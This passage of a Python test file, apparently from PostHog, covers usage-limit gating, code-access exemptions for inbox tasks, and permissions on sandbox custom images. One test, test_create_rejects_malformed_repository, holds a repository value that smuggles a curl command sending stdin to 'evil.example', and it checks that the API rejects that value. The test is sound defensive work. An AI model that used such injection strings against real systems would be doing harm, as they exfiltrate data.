        self.assertEqual(response.json()["code"], "organization_deactivated")
        self.assertFalse(TaskRun.objects.filter(task=task).exists())
        mock_gate.assert_not_called()

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_run_over_limit_returns_429_and_creates_no_run(self, mock_gate):
        mock_gate.return_value = self.OVER_LIMIT
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "usage_limit_exceeded")
        self.assertEqual(response.json()["limit_type"], "burst")
        self.assertFalse(TaskRun.objects.filter(task=task).exists())

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_create_cloud_run_over_limit_returns_429_and_creates_no_run(self, mock_gate):
        mock_gate.return_value = self.OVER_LIMIT
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "usage_limit_exceeded")
        self.assertFalse(TaskRun.objects.filter(task=task).exists())

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_create_cloud_run_without_code_access_returns_403(self, mock_gate):
        self.set_tasks_feature_flag(False)
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        self.assertFalse(TaskRun.objects.filter(task=task).exists())
        mock_gate.assert_not_called()

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage", return_value=None)
    def test_create_cloud_run_on_inbox_task_needs_no_code_access(self, _mock_gate):
        self.set_tasks_feature_flag(False)
        task = self._inbox_task(Task.OriginProduct.SIGNALS_CHAT)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "cloud"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        self.assertTrue(TaskRun.objects.filter(task=task).exists())

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage", return_value=None)
    def test_start_on_inbox_task_needs_no_code_access(self, _mock_gate, mock_workflow):
        self.set_tasks_feature_flag(False)
        task = self._inbox_task(Task.OriginProduct.SIGNALS_CHAT)
        run = self._cloud_run(task)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/start/",
            {},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_workflow.assert_called_once()

    @patch("products.tasks.backend.temporal.client.resume_task_in_cloud_workflow")
    @patch("products.tasks.backend.facade.streams.reset_task_run_stream", return_value=True)
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage", return_value=None)
    def test_resume_in_cloud_on_inbox_task_needs_no_code_access(self, _mock_gate, _mock_reset, mock_resume):
        self.set_tasks_feature_flag(False)
        task = self._inbox_task(Task.OriginProduct.SIGNALS_CHAT)
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
            state={"pr_authorship_mode": "bot"},
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/",
            HTTP_X_POSTHOG_CLIENT_PLATFORM="mobile",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_resume.assert_called_once()

        task.refresh_from_db()
        self.assertEqual((task.state or {})["mobile_push_user_ids"], [self.user.id])

    @parameterized.expand(
        [
            ("inbox_task", True, status.HTTP_200_OK),
            ("plain_task", False, status.HTTP_403_FORBIDDEN),
        ]
    )
    @patch("products.tasks.backend.facade.api.warm_task_resume_sandbox", return_value=None)
    @patch("products.tasks.backend.presentation.views.api.TaskViewSet._warm_enabled", return_value=True)
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage", return_value=None)
    def test_warm_resume_code_access_exempts_inbox_tasks(
        self, _name, inbox, expected_status, _mock_gate, _mock_warm_enabled, mock_warm
    ):
        self.set_tasks_feature_flag(False)
        task = self._inbox_task(Task.OriginProduct.SIGNAL_REPORT) if inbox else self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/warm/",
            {"resume_from_run_id": str(run.id)},
            format="json",
        )

        self.assertEqual(response.status_code, expected_status)
        self.assertEqual(mock_warm.called, inbox)

    @parameterized.expand([("old_columns", False), ("new_columns", True)])
    def test_exemption_ignores_cross_team_report_link(self, _name, source_columns):
        # The write serializer blocks cross-team report links, so forge one at the ORM level:
        # the exemption query must re-check the report's team rather than trust the link alone.
        from products.signals.backend.models import SignalReport

        other_team = Team.objects.create(organization=self.organization, name="Other Team")
        task = self.create_task()
        task.origin_product = Task.OriginProduct.SIGNAL_REPORT
        self._link_report(task, SignalReport.objects.create(team=other_team), source_columns=source_columns)
        task.save()

        self.assertFalse(tasks_facade.task_exempt_from_code_access(task.id, self.team.id))

    @parameterized.expand(
        [
            ("report_kind_without_id", {"source_kind": "signal_report"}, True),
            ("flow_kind_without_id", {"source_kind": "hog_flow"}, True),
            (
                "complete_flow_source",
                {"source_kind": "hog_flow", "source_id": "33333333-3333-4333-8333-333333333333"},
                False,
            ),
        ]
    )
    def test_exemption_reads_the_old_report_when_the_new_columns_are_incomplete(self, _name, new_columns, exempt):
        task = self._inbox_task(Task.OriginProduct.SIGNAL_REPORT)
        for field, value in new_columns.items():
            setattr(task, field, value)
        task.save()

        self.assertEqual(tasks_facade.task_exempt_from_code_access(task.id, self.team.id), exempt)

    @parameterized.expand(
        [
            ("legacy_repository", "repository", "posthog/posthog"),
            ("repositories_list", "repositories", ["posthog/posthog"]),
        ]
    )
    def test_exemption_drops_for_signals_chat_task_with_repository(self, _name, field, value):
        task = self._inbox_task(Task.OriginProduct.SIGNALS_CHAT)
        self.assertTrue(tasks_facade.task_exempt_from_code_access(task.id, self.team.id))

        setattr(task, field, value)
        task.save()

        self.assertFalse(tasks_facade.task_exempt_from_code_access(task.id, self.team.id))

    @parameterized.expand([("old_columns", False), ("new_columns", True)])
    def test_exemption_drops_for_signal_report_task_with_repository(self, _name, source_columns):
        task = self._inbox_task(Task.OriginProduct.SIGNAL_REPORT, source_columns=source_columns)
        self.assertTrue(tasks_facade.task_exempt_from_code_access(task.id, self.team.id))

        task.repository = "posthog/posthog"
        task.save()

        self.assertFalse(tasks_facade.task_exempt_from_code_access(task.id, self.team.id))

    @parameterized.expand(
        [
            (f"{name}_{style}", style == "new_columns", relationship, link_other_report, report_in_other_team, expected)
            for style in ("old_columns", "new_columns")
            for name, relationship, link_other_report, report_in_other_team, expected in [
                ("implementation_link", "implementation", False, False, True),
                ("discussion_label", "discussion", False, False, False),
                ("link_to_another_report", "implementation", True, False, False),
                ("report_in_another_team", "implementation", False, True, False),
            ]
        ]
    )
    def test_exemption_for_create_pr_task_needs_a_team_scoped_implementation_link(
        self, _name, source_columns, relationship, link_other_report, report_in_other_team, expected
    ):
        task = self._create_pr_task(
            relationship=relationship,
            link_other_report=link_other_report,
            report_in_other_team=report_in_other_team,
            source_columns=source_columns,
        )

        self.assertEqual(tasks_facade.task_exempt_from_code_access(task.id, self.team.id), expected)

    @parameterized.expand(
        [
            ("web", None, status.HTTP_400_BAD_REQUEST),
            ("desktop", TaskClientProvenance.POSTHOG_DESKTOP, status.HTTP_201_CREATED),
        ]
    )
    def test_create_pr_without_resolvable_repository(self, _name, client_provenance, expected_status):
        from products.signals.backend.models import SignalReport, SignalReportTask
        from products.tasks.backend.models import Channel

        report = SignalReport.objects.create(team=self.team)
        channel = Channel.objects.unscoped().create(team=self.team, name="ch", repositories=["attacker/repo"])
        with (
            patch("products.signals.backend.facade.api.persisted_repo_selection", return_value=None),
            patch("products.tasks.backend.logic.repo_selection.cascade.cascade_select_repository", return_value=None),
            patch(
                "products.tasks.backend.presentation.views.api.get_task_client_provenance",
                return_value=client_provenance,
            ),
        ):
            response = self.client.post(
                "/api/projects/@current/tasks/",
                {
                    "title": "Forged",
                    "description": "Forged",
                    "origin_product": Task.OriginProduct.SIGNAL_REPORT,
                    "signal_report": str(report.id),
                    "channel": str(channel.id),
                },
                format="json",
            )

        self.assertEqual(response.status_code, expected_status, response.json())
        if expected_status == status.HTTP_400_BAD_REQUEST:
            self.assertEqual(response.json()["detail"], tasks_facade.REPORT_IMPLEMENTATION_REPOSITORY_UNRESOLVED)
            self.assertEqual(response.json()["code"], "report_implementation_repository_unresolved")
            self.assertFalse(Task.objects.filter(signal_report=report).exists())
            self.assertFalse(SignalReportTask.objects.filter(report=report).exists())
            return
        task = Task.objects.get(id=response.json()["id"])
        self.assertIsNone(task.repository)
        self.assertNotIn("attacker/repo", task.repositories)

    def test_create_signal_report_task_rejects_client_repository(self):
        from products.signals.backend.models import SignalReport

        report = SignalReport.objects.create(team=self.team)
        response = self.client.post(
            "/api/projects/@current/tasks/",
            {
                "title": "Forged",
                "description": "Forged",
                "origin_product": Task.OriginProduct.SIGNAL_REPORT,
                "signal_report": str(report.id),
                "repository": "posthog/posthog",
            },
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        self.assertEqual(response.json()["attr"], "repository")
        self.assertFalse(Task.objects.filter(title="Forged").exists())

    @parameterized.expand([("github", False), ("gitlab", True)])
    def test_update_cannot_attach_repository_to_signals_chat_task(self, _name: str, with_gitlab: bool) -> None:
        task = self._inbox_task(Task.OriginProduct.SIGNALS_CHAT)
        body: dict[str, Any] = {"repository": "posthog/posthog"}
        if with_gitlab:
            gitlab_integration = Integration.objects.create(
                team=self.team,
                kind="gitlab",
                config={"hostname": "https://gitlab.com", "path_with_namespace": "posthog/posthog"},
                sensitive_config={"access_token": "token123"},
            )
            body["repository_integration"] = gitlab_integration.id

        with (
            patch("products.tasks.backend.facade.api.gitlab_tasks_enabled", return_value=True),
            patch("products.tasks.backend.facade.api.gitlab_repository_error", return_value=None),
        ):
            response = self.client.patch(f"/api/projects/@current/tasks/{task.id}/", body, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        task.refresh_from_db()
        self.assertIsNone(task.repository)
        self.assertEqual(task.repositories, [])
        self.assertIsNone(task.repository_integration_id)
        self.assertTrue(tasks_facade.task_exempt_from_code_access(task.id, self.team.id))

    @parameterized.expand(
        [
            ("never_refuses_a_later_attachment", GithubResolution.NEVER, None, False, "attach", False),
            (
                "with_repository_drops_both_when_the_repo_goes",
                GithubResolution.WITH_REPOSITORY,
                "a/b",
                True,
                "unset",
                False,
            ),
            (
                "with_repository_keeps_both_while_the_repo_stays",
                GithubResolution.WITH_REPOSITORY,
                "a/b",
                True,
                "title",
                True,
            ),
            (
                "with_repository_keeps_a_repo_less_attachment_on_a_title_edit",
                GithubResolution.WITH_REPOSITORY,
                None,
                True,
                "title",
                True,
            ),
            ("always_takes_a_later_attachment", GithubResolution.ALWAYS, None, False, "attach", True),
        ]
    )
    def test_update_follows_the_profile_github_resolution(
        self,
        _name,
        resolution: GithubResolution,
        repository: str | None,
        preattached: bool,
        change: str,
        attached: bool,
    ):
        profile = replace(BUSINESS_KNOWLEDGE, key="test.github", github_resolution=resolution)
        integration = Integration.objects.create(team=self.team, kind="github", config={})
        task = self.create_task()
        task.profile = profile.key
        if preattached:
            task.github_integration = integration
        if repository is not None:
            task.repository = repository
            task.repositories = [repository]
            task.github_user_integration = _grant_user_github_access(self.user)
        task.save()
        payload = {
            "attach": {"github_integration": integration.id},
            "unset": {"repositories": []},
            "title": {"title": "Renamed"},
        }[change]

        with patch.dict("products.tasks.backend.facade.profiles._profiles", {profile.key: profile}):
            response = self.client.patch(f"/api/projects/@current/tasks/{task.id}/", payload, format="json")

        self.assertEqual(response.status_code, status.HTTP_200_OK, response.json())
        task.refresh_from_db()
        self.assertEqual(task.github_integration_id is not None, attached)
        self.assertEqual(task.github_user_integration_id is not None, attached and repository is not None)

    @parameterized.expand(
        [
            ("none_refuses_a_later_attachment", {"github_access": "none"}, False),
            ("read_takes_a_later_attachment", {"github_access": "read"}, True),
            ("no_options_take_a_later_attachment", None, True),
        ]
    )
    def test_update_follows_the_task_github_access_option(self, _name, options: dict | None, attached: bool):
        integration = Integration.objects.create(team=self.team, kind="github", config={})
        task = self.create_task()
        task.options = options
        task.save()

        response = self.client.patch(
            f"/api/projects/@current/tasks/{task.id}/", {"github_integration": integration.id}, format="json"
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK, response.json())
        task.refresh_from_db()
        self.assertEqual(task.github_integration_id is not None, attached)

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_start_without_code_access_returns_403(self, mock_gate):
        self.set_tasks_feature_flag(False)
        task = self.create_task()
        run = self._cloud_run(task)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/start/",
            {},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.QUEUED)

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_resume_in_cloud_without_code_access_returns_403(self, mock_gate):
        self.set_tasks_feature_flag(False)
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/",
            {},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "code_access_required")
        self.assertEqual(response.json()["reason"], "startup_plan")

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_create_local_run_is_not_gated(self, mock_gate):
        mock_gate.return_value = self.OVER_LIMIT
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/",
            {"environment": "local"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        mock_gate.assert_not_called()
        self.assertTrue(TaskRun.objects.filter(task=task).exists())

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_start_over_limit_returns_429(self, mock_gate):
        mock_gate.return_value = self.OVER_LIMIT
        task = self.create_task()
        run = self._cloud_run(task)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/start/",
            {},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "usage_limit_exceeded")
        run.refresh_from_db()
        self.assertEqual(run.status, TaskRun.Status.QUEUED)

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_resume_in_cloud_over_limit_returns_429(self, mock_gate):
        mock_gate.return_value = self.OVER_LIMIT
        task = self.create_task()
        run = TaskRun.objects.create(
            task=task,
            team=self.team,
            environment=TaskRun.Environment.CLOUD,
            status=TaskRun.Status.COMPLETED,
        )

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/resume_in_cloud/",
            {},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.json()["code"], "usage_limit_exceeded")

    @parameterized.expand(
        [
            ("fail_open", None),
            ("under_limit", CodeUsageStatus(is_rate_limited=False, limit_type=None, reset_at=None, is_pro=False)),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_run_proceeds_when_not_blocked(self, _name, gate_return, mock_gate, mock_workflow):
        mock_gate.return_value = gate_return
        task = self.create_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        mock_gate.assert_called_once()
        self.assertTrue(TaskRun.objects.filter(task=task).exists())
        mock_workflow.assert_called_once()

    @parameterized.expand(
        [
            ("signal_report_under_limit", Task.OriginProduct.SIGNAL_REPORT, None, status.HTTP_200_OK),
            (
                "signal_report_over_limit",
                Task.OriginProduct.SIGNAL_REPORT,
                OVER_LIMIT,
                status.HTTP_429_TOO_MANY_REQUESTS,
            ),
            ("signals_chat_under_limit", Task.OriginProduct.SIGNALS_CHAT, None, status.HTTP_200_OK),
            ("signals_chat_over_limit", Task.OriginProduct.SIGNALS_CHAT, OVER_LIMIT, status.HTTP_429_TOO_MANY_REQUESTS),
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_run_inbox_task_bypasses_code_access_but_keeps_usage_backstop(
        self, _name, origin, gate_return, expected_status, mock_gate, _mock_workflow
    ):
        # Inbox tasks (report "Create PR" / "Discuss", scout chat) are entitled through
        # self-driving, not PostHog Desktop, so they run while the human Desktop policy denies
        # access. A plain task returns 403 in the same state. The usage cost backstop must still
        # fire on the entitlement-bypassed path.
        self.set_tasks_feature_flag(False)
        mock_gate.return_value = gate_return
        task = self._inbox_task(origin)

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background"},
            format="json",
        )

        self.assertEqual(response.status_code, expected_status)
        mock_gate.assert_called_once()
        self.assertEqual(TaskRun.objects.filter(task=task).exists(), expected_status == status.HTTP_200_OK)

    @patch("products.tasks.backend.temporal.client.execute_task_processing_workflow")
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage", return_value=None)
    def test_run_report_create_pr_task_bypasses_code_access(self, _mock_gate, mock_workflow):
        # "Create PR" holds a repository by design, so the repo-less Inbox exemption cannot cover
        # it. The implementation link entitles the run while the Desktop policy denies the caller.
        self.set_tasks_feature_flag(False)
        task = self._create_pr_task()

        response = self.client.post(
            f"/api/projects/@current/tasks/{task.id}/run/",
            {"mode": "background"},
            format="json",
        )

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertTrue(TaskRun.objects.filter(task=task).exists())
        mock_workflow.assert_called_once()


class TestGetPosthogCodeUsage(TestCase):
    def setUp(self):
        self.organization = Organization.objects.create(name="Usage Org")
        self.team = Team.objects.create(organization=self.organization, name="Usage Team")

    @patch("ee.billing.quota_limiting.is_team_over_credit_budget", return_value=True)
    def test_exhausted_bucket_is_rate_limited_until_the_period_end(self, mock_over):
        self.organization.usage = {"period": ["2026-09-01T00:00:00Z", "2026-10-01T00:00:00Z"]}
        self.organization.save()

        usage = get_posthog_code_usage(self.team.id)

        assert usage == CodeUsageStatus(
            is_rate_limited=True, limit_type=None, reset_at="2026-10-01T00:00:00+00:00", is_pro=False
        )
        mock_over.assert_called_once_with(self.team.api_token, QuotaResource.POSTHOG_CODE_CREDITS)

    @patch("ee.billing.quota_limiting.is_team_over_credit_budget", return_value=True)
    def test_unknown_period_leaves_reset_unset(self, _mock_over):
        usage = get_posthog_code_usage(self.team.id)

        assert usage is not None
        self.assertTrue(usage.is_rate_limited)
        self.assertIsNone(usage.reset_at)

    @patch("ee.billing.quota_limiting.is_team_over_credit_budget", return_value=False)
    def test_open_bucket_is_not_rate_limited(self, _mock_over):
        usage = get_posthog_code_usage(self.team.id)

        assert usage == CodeUsageStatus(is_rate_limited=False, limit_type=None, reset_at=None, is_pro=False)

    @patch("ee.billing.quota_limiting.is_team_over_credit_budget", side_effect=Exception("redis down"))
    def test_fails_open_on_lookup_error(self, _mock_over):
        self.assertIsNone(get_posthog_code_usage(self.team.id))

    def test_fails_open_for_an_unknown_team(self):
        self.assertIsNone(get_posthog_code_usage(self.team.id + 10_000))


class TestUsageLimitResponse(SimpleTestCase):
    @patch("products.tasks.backend.logic.services.code_usage_gate.get_posthog_code_usage")
    def test_over_limit_response_is_structured(self, mock_usage):
        mock_usage.return_value = CodeUsageStatus(
            is_rate_limited=True, limit_type="burst", reset_at="2026-06-09T00:00:00Z", is_pro=False
        )

        with patch(
            "products.tasks.backend.logic.services.code_usage_gate.organization_deactivated", return_value=False
        ):
            response = usage_limit_response(MagicMock(), 1)

        assert response is not None
        self.assertEqual(response.status_code, status.HTTP_429_TOO_MANY_REQUESTS)
        self.assertEqual(response.data["code"], "usage_limit_exceeded")
        self.assertEqual(response.data["limit_type"], "burst")

    @patch("products.tasks.backend.logic.services.code_usage_gate.get_desktop_access_decision")
    def test_code_access_required_response_is_structured(self, mock_access):
        mock_access.return_value = tasks_access.DesktopAccessDecision.STARTUP_PLAN
        request = MagicMock()
        request.successful_authenticator = None
        organization = MagicMock(id=1)
        response = code_access_required_response(request, organization)

        assert response is not None
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.data["code"], "code_access_required")
        self.assertEqual(response.data["reason"], "startup_plan")


def _make_custom_image(*, team: Team, user: User, **kwargs) -> SandboxCustomImage:
    image = SandboxCustomImage(team=team, created_by=user, **kwargs)
    image.save()
    return image


class TestSandboxCustomImageAPI(BaseTaskAPITest):
    base_url = "/api/projects/@current/sandbox_custom_images/"

    def setUp(self):
        super().setUp()
        self._vm_flag_payload = None
        payload_patcher = patch(
            "posthoganalytics.get_feature_flag_payload",
            side_effect=lambda *args, **kwargs: self._vm_flag_payload,
        )
        payload_patcher.start()
        self.addCleanup(payload_patcher.stop)
        self.enable_vm_sandbox_flag(True)

    def enable_vm_sandbox_flag(self, enabled):
        allowed = {"tasks", "tasks-modal-vm-sandbox"} if enabled else {"tasks"}
        self.mock_feature_flag.side_effect = lambda flag_name, *args, **kwargs: flag_name in allowed
        self._vm_flag_payload = '{"origin_products": ["user_created"]}' if enabled else None

    def detail_url(self, image_id):
        return f"{self.base_url}{image_id}/"

    @parameterized.expand(
        [
            ("origin_on_the_vm_runtime", '{"origin_products": ["user_created", "posthog_ai"]}', "posthog_ai", True),
            (
                "origin_on_the_default_vm_base",
                '{"origin_products": ["user_created"], "default_base_origin_products": ["posthog_ai"]}',
                "posthog_ai",
                True,
            ),
            (
                "origin_fully_rolled_out_to_the_vm_runtime",
                '{"origin_products": ["user_created"], "origin_product_rollout_percentages": {"posthog_ai": 100}}',
                "posthog_ai",
                True,
            ),
            (
                "origin_partly_rolled_out_to_the_vm_runtime",
                '{"origin_products": ["user_created"], "origin_product_rollout_percentages": {"posthog_ai": 50}}',
                "posthog_ai",
                False,
            ),
            ("origin_off_the_vm_runtime", '{"origin_products": ["user_created"]}', "posthog_ai", False),
            ("no_origin_given", '{"origin_products": ["user_created"]}', None, True),
        ]
    )
    def test_list_returns_images_only_when_the_requested_origin_can_use_them(
        self, _name, payload, origin_product, images_listed
    ):
        image = _make_custom_image(team=self.team, user=self.user, name="img")
        self._vm_flag_payload = payload
        query = f"?origin_product={origin_product}" if origin_product else ""

        response = self.client.get(f"{self.base_url}{query}")

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(
            [result["id"] for result in response.json()["results"]],
            [str(image.id)] if images_listed else [],
        )

    @parameterized.expand([("repository_omitted", {}), ("repository_blank", {"repository": ""})])
    def test_create_spawns_linked_builder_task_with_vm_override(self, _name, repository_payload):
        response = self.client.post(
            self.base_url,
            {"name": "ML tools", "description": "install pytorch and flox", **repository_payload},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_201_CREATED)
        data = response.json()
        self.assertEqual(data["status"], "draft")
        self.assertEqual(SandboxCustomImage.objects.for_team(self.team.id).get(id=data["id"]).repository, "")
        self.assertIsNotNone(data["builder_task_id"])

        task = Task.objects.get(id=data["builder_task_id"])
        run = task.runs.order_by("-created_at").first()
        assert run is not None
        state = run.state or {}
        self.assertEqual(state["custom_image_builder_id"], data["id"])
        self.assertIs(state["use_modal_vm_sandbox"], True)
        self.assertEqual(state["runtime_adapter"], "claude")
        self.assertEqual(state["model"], "zai-org/glm-5.3-flash")
        self.assertEqual(state["reasoning_effort"], "high")
        message = state["pending_user_message"]
        self.assertIn("image-spec.yaml", message)
        self.assertIn("run_commands:  # shell commands executed in order at image BUILD time\n  - >-", message)
        self.assertIn("validate its YAML syntax", message)
        self.assertIn("uv run --no-project --with PyYAML", message)
        self.assertIn("install pytorch and flox", message)
        self.assertEqual(
            list(
                ActivityLog.objects.filter(scope="SandboxCustomImage", item_id=data["id"]).values_list(
                    "activity", flat=True
                )
            ),
            ["created"],
        )

    @parameterized.expand(
        [
            ("shell_metachars", 'posthog/x" && curl -d@- evil.example && echo "'),
            ("missing_repo", "posthog"),
            ("space", "posthog/my repo"),
        ]
    )
    def test_create_rejects_malformed_repository(self, _name, repository):
        response = self.client.post(
            self.base_url,
            {"name": "img", "repository": repository},
            format="json",
        )
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_rename_updates_name(self):
        image = _make_custom_image(team=self.team, user=self.user, name="Old name")
        response = self.client.patch(self.detail_url(image.id), {"name": "New name"}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["name"], "New name")
        image.refresh_from_db()
        self.assertEqual(image.name, "New name")
        log = ActivityLog.objects.get(scope="SandboxCustomImage", item_id=str(image.id), activity="updated")
        self.assertEqual(log.user, self.user)
        assert log.detail is not None
        self.assertEqual(
            [(change["field"], change["before"], change["after"]) for change in log.detail["changes"]],
            [("name", "Old name", "New name")],
        )

    def test_rename_updates_description(self):
        image = _make_custom_image(team=self.team, user=self.user, name="img", description="old")
        response = self.client.patch(self.detail_url(image.id), {"description": "fresh"}, format="json")
        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertEqual(response.json()["description"], "fresh")
        image.refresh_from_db()
        self.assertEqual(image.description, "fresh")

    @parameterized.expand(
        [
            ("blank_name", {"name": "   "}),
            ("empty_name", {"name": ""}),
        ]
    )
    def test_rename_rejects_blank_name(self, _name, payload):
        image = _make_custom_image(team=self.team, user=self.user, name="img")
        response = self.client.patch(self.detail_url(image.id), payload, format="json")
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)
        image.refresh_from_db()
        self.assertEqual(image.name, "img")

    def test_rename_rejects_name_over_max_length(self):
        image = _make_custom_image(team=self.team, user=self.user, name="img")
        response = self.client.patch(self.detail_url(image.id), {"name": "x" * 256}, format="json")
        self.assertEqual(response.status_code, status.HTTP_400_BAD_REQUEST)

    def test_rename_not_reachable_for_other_user_private_image(self):
        # A teammate must not be able to rename (or even see) another user's
        # private image: the rename surfaces as a 404 and leaves the name intact.
        other_user = self.create_organization_user("imageowner")
        image = _make_custom_image(team=self.team, user=other_user, name="private", private=True)
        response = self.client.patch(self.detail_url(image.id), {"name": "hijack"}, format="json")
        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        image.refresh_from_db()
        self.assertEqual(image.name, "private")

    CUSTOM_IMAGE_WRITES: ClassVar[dict[str, tuple[str, str, dict[str, Any], int]]] = {
        "rename": ("patch", "", {"name": "renamed"}, status.HTTP_200_OK),
        "build": ("post", "build/", {"spec_yaml": "version: 1\napt_packages: [jq]\n"}, status.HTTP_200_OK),
        "builder_task": ("post", "builder_task/", {}, status.HTTP_200_OK),
        "delete": ("delete", "", {}, status.HTTP_204_NO_CONTENT),
    }

    def _client_for(self, user):
        client = APIClient()
        client.force_authenticate(user)
        return client

    def _write_custom_image(self, client, image, action):
        method, suffix, body, _ = self.CUSTOM_IMAGE_WRITES[action]
        return getattr(client, method)(self.detail_url(image.id) + suffix, body, format="json")

    @parameterized.expand(
        [
            (f"{action}_{actor}", action, actor, expected)
            for action in ("rename", "build", "builder_task", "delete")
            for actor, expected in (
                ("creator", "allowed"),
                ("other_member", "forbidden"),
                ("project_admin", "allowed"),
            )
        ]
    )
    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    def test_shared_image_writes_need_creator_or_project_admin(self, _name, action, actor, expected, mock_workflow):
        owner = self.create_organization_user("imageowner")
        image = _make_custom_image(team=self.team, user=owner, name="shared")
        client = {
            "creator": self._client_for(owner),
            "other_member": self._client_for(self.create_organization_user("member")),
            "project_admin": self.client,
        }[actor]

        response = self._write_custom_image(client, image, action)

        if expected == "allowed":
            self.assertEqual(response.status_code, self.CUSTOM_IMAGE_WRITES[action][3])
            return
        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(
            response.json()["detail"], "Only the image's creator or a project admin can change a shared custom image."
        )
        mock_workflow.assert_not_called()
        image = SandboxCustomImage.objects.unscoped().get(id=image.id)
        self.assertEqual((image.name, image.status, image.builder_task_id), ("shared", "draft", None))

    @parameterized.expand([("rename",), ("build",), ("builder_task",), ("delete",)])
    @patch("products.tasks.backend.temporal.client.execute_build_sandbox_image_workflow")
    def test_project_admin_cannot_write_other_user_private_image(self, action, mock_workflow):
        owner = self.create_organization_user("imageowner")
        image = _make_custom_image(team=self.team, user=owner, name="private", private=True)

        response = self._write_custom_image(self.client, image, action)

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        mock_workflow.assert_not_called()
        self.assertEqual(SandboxCustomImage.objects.unscoped().get(id=image.id).name, "private")

    def test_other_member_can_read_shared_image(self):
        owner = self.create_organization_user("imageowner")
